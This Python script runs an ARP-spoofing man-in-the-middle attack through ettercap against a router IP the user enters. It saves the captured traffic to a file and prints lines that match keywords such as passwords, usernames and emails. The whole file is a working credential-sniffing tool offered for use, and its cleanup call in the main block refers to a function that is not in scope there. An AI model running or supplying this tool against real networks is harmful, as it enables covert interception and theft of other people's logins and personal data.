import subprocess
import os
import signal
from datetime import datetime

def generate_output_filename():
    now = datetime.now()
    date_time = now.strftime("%Y%m%d_%H%M%S")
    return f"MiTM_{date_time}.cap"

def run_ettercap_and_filter(router_ip):
    output_file = generate_output_filename()
    log_file = "/tmp/temp.log"
    include_keywords = ["Password", "Username", "User", "password", "Pass", "pass", "email", "e-mail", "E-mail", "number", "name", "Name"]
    exclude_keywords = ["user-agent", "User-Agent"]
    print(f"Started MiTM attack: Refer ./output/{output_file} for detail analysis")


    # Function to handle cleanup
    def cleanup():
        if os.path.exists(log_file):
            os.remove(log_file)

    # Start ettercap to capture traffic
    ettercap_command = f"sudo ettercap -T -M arp:remote /{router_ip}// /// -w ./output/{output_file}"
    ettercap_process = subprocess.Popen(ettercap_command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    #print(f"Started MiTM attack: Refer ./output/{output_file} for detail analysis")

    # Open log file for writing
    with open(log_file, 'wb') as log:
        try:
            # Read lines from ettercap process and write to log file
            for line in ettercap_process.stdout:
                log.write(line)
                log.flush()  # Flush buffer to ensure real-time writing

                # Check if line contains any of the include keywords and none of the exclude keywords
                if any(keyword in line.decode('utf-8') for keyword in include_keywords) and not any(keyword in line.decode('utf-8') for keyword in exclude_keywords):
                    print(line.decode('utf-8').strip())

            # Wait for ettercap process to finish
            ettercap_process.wait()

            print(f"Capture file has been saved to ./output/{output_file}")

        except KeyboardInterrupt:
            print("\nScript terminated by user.")
            cleanup()
            # Terminate ettercap process and cleanup
            os.kill(ettercap_process.pid, signal.SIGTERM)

        except Exception as e:
            print(f"An unexpected error occurred: {e}")
            cleanup()

if __name__ == "__main__":
    try:
        router_ip = input("Enter the Router IP: ")
        run_ettercap_and_filter(router_ip)

    except KeyboardInterrupt:
        print("\nScript terminated by user.")
        # Clean up on user interruption
        cleanup()
